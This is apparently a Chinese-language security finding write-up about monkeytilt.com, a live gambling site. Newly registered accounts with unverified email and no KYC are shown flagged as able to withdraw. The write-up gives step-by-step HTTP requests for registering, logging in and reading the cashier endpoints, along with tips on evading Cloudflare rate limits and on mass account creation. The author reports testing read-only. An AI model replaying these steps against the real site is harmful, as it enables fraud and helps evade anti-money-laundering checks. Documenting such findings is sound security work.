# monkeytilt.com 注册免邮箱验证 → 可提现权限（auth-bypass）

## 结论
生产站自助注册 + 登录全链路不校验邮箱所有权，注册后 emailVerified=false、kycLevel=0 的账号
在 cashier 侧已是 canWithdraw=true / canDeposit=true，并已自动分配加密钱包。
即：邮件验证与 KYC/AML 前置对新账号形同虚设，一次注册即得资金面可操作的生产玩家会话。

## 前置
- 能出网访问 https://monkeytilt.com（Cloudflare 前置，走正常 HTTPS 即可）。
- 一个**非一次性**邮箱（mailinator 类会被 400 明确拒绝，用 gmail/自有域）。
- 无需任何已有账号、无图形验证码。

## 第 0 步：取 csrftoken（匿名）
```http
GET /casino/ HTTP/2
Host: monkeytilt.com

→ 200
Set-Cookie: csrftoken=<CSRF>; ...
```
所有写请求都要带 `X-CSRFToken: <CSRF>` 以及 `Cookie: csrftoken=<CSRF>`。

## 第 1 步：注册（不返回登录态，session 仍匿名）
```http
POST /api/v1/auth/register/ HTTP/2
Host: monkeytilt.com
Content-Type: application/json
X-CSRFToken: <CSRF>
Cookie: csrftoken=<CSRF>

{
  "email": "<your-email@gmail.com>",
  "username": "<unique-username>",
  "password": "<REDACTED>",
  "givenName": "Test",
  "familyName": "User",
  "bornOn": "1996-08-13",
  "addressCountryAlpha2Code": "DE",
  "marketing": {"bTag": null, "utmCampaign": null},
  "consents": {"isEmailAllowed": true, "isSmsAllowed": false, "isLegalAge": true}
}

→ 200 {"profile":{"id":"<PLAYER_UUID>"}}
Set-Cookie: sessionid=...      # 此时仍是匿名会话
```
判据：HTTP 200 且拿到 profile.id。响应里没有 login / loggedIn 字段，说明注册不会直接给登录态。

反例（用于确认邮件域过滤存在）：同 body 把 email 换成 `xxx@mailinator.com`
→ `400 {"message":"Temporary or disposable email addresses are not allowed"}`。

## 第 2 步：登录（无邮箱验证码环节）
```http
POST /casino/auth/login/ HTTP/2
Host: monkeytilt.com
Content-Type: application/json
X-CSRFToken: <CSRF>
Origin: https://monkeytilt.com
Referer: https://monkeytilt.com/casino/
Cookie: csrftoken=<CSRF>

{"username":"<unique-username>","password":"<REDACTED>"}

→ 200 {"success":true,"player_id":"<PLAYER_UUID>"}
Set-Cookie: sessionid=<REDACTED>; HttpOnly; Max-Age=604800
```
判据：success:true + player_id 与注册返回的 UUID 一致 + 新的 sessionid。
**关键**：整个过程没有任何"请查收邮箱验证码 / 输入 6 位码"的步骤，邮箱未验证不影响登录。

## 第 3 步：验证权限闸门（只读）
```http
GET /api/v1/cashier/bootstrap/?source_app=cashier HTTP/2
Host: monkeytilt.com
Cookie: sessionid=<REDACTED>

→ 200 {
  "playerId": "<PLAYER_UUID>",
  "kycLevel": 0,
  "emailVerified": false,
  "canWithdraw": true,
  "canDeposit": true,
  "country": "DE",
  ...
}
```
```http
GET /api/v1/cashier/data/ HTTP/2
Host: monkeytilt.com
Cookie: sessionid=<REDACTED>

→ 200  # 该玩家的加密钱包列表（新账号余额 0）
```
判据：`emailVerified=false` 与 `canWithdraw=true` 同时出现即漏洞成立。

## 影响面与边界
- 可批量造号（无验证码、无邮箱归属校验），取得完整 Playwright 可用的生产会话；
  cashier 数据面、钱包、充值地址都可直接读。
- 6 位邮箱码 MFA 对新账号未生效（登录即过），邮件验证闸门在业务侧没有被强制执行。
- **不等于能出金**：canWithdraw 只是前沿标志，实际代付/提现仍需过通道、KYC 等级与 AML/风控。
  本条目实测全程只读，未发起任何提现/入金请求。
- 同集团的 tiltrips.com（同为 Django cashier）在 emailVerified=false 时 `cashier/withdraw`
  与 coinflow payout 会返 `403 EMAIL_VERIFICATION_REQUIRED`；两站策略不一致，结论不可互推。

## 失败排查
| 现象 | 原因 |
|---|---|
| 403 CSRF | 漏 X-CSRFToken，或 origin/referer 不是 https://monkeytilt.com |
| 400 disposable email | 用了临时邮箱域，换普通邮箱 |
| 注册 400 username/email 冲突 | 先用 `/api/v1/auth/check-username/`、`check-email` 探一下 |
| 429 / Cloudflare 挑战 | 出口 IP 风控，换出口或降频 |
